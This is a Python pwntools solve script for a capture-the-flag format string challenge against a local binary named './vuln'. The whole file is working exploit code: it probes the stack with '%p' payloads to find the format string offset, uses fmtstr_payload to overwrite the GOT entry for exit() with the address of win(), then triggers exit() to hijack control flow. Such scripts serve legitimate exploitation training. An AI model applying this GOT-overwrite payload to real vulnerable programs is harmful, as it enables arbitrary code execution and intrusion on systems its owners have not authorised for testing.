#!/usr/bin/env python3
"""
solve.py — Challenge 02: Format String Exploit
Technique:
  Round 1 → Probe stack with %p to find format string argument index
  Round 2 → Overwrite GOT[exit] with win() using fmtstr_payload
  Round 3 → Trigger exit() → redirected to win()
"""

from pwn import *

BINARY = './vuln'
elf    = ELF(BINARY, checksec=False)
context.binary    = elf
context.log_level = 'info'

# ── Key addresses ──────────────────────────────────────────────────────────
win_addr  = elf.sym['win']
exit_got  = elf.got['exit']
log.info(f"win()      @ {hex(win_addr)}")
log.info(f"GOT[exit]  @ {hex(exit_got)}")

# ── Step 1: Find format string offset ─────────────────────────────────────
# Probe: AAAA.%1$p.%2$p ... look for 0x41414141
FMT_OFFSET = 6    # adjust if needed; use probe loop below

def find_fmt_offset(p) -> int:
    for i in range(1, 20):
        payload = b'AAAA.' + b'%' + str(i).encode() + b'$p'
        p.sendlineafter(b'format string: ', payload)
        out = p.recvline()
        if b'0x41414141' in out or b'41414141' in out:
            log.success(f"Format string offset: {i}")
            return i
    return 6   # fallback

# ── Step 2: Overwrite GOT[exit] with win() ────────────────────────────────
def exploit():
    p = process(BINARY)

    # Round 1 — find offset
    offset = find_fmt_offset(p)

    # Round 2 — write win() to GOT[exit]
    writes  = {exit_got: win_addr}
    payload = fmtstr_payload(offset, writes, write_size='short')
    p.sendlineafter(b'format string: ', payload)
    p.recvline()

    # Round 3 — trigger exit() (or just let main reach return)
    p.sendlineafter(b'format string: ', b'%p')
    p.recvline()

    out = p.recvall(timeout=2)
    log.success(out.decode())

if __name__ == '__main__':
    exploit()
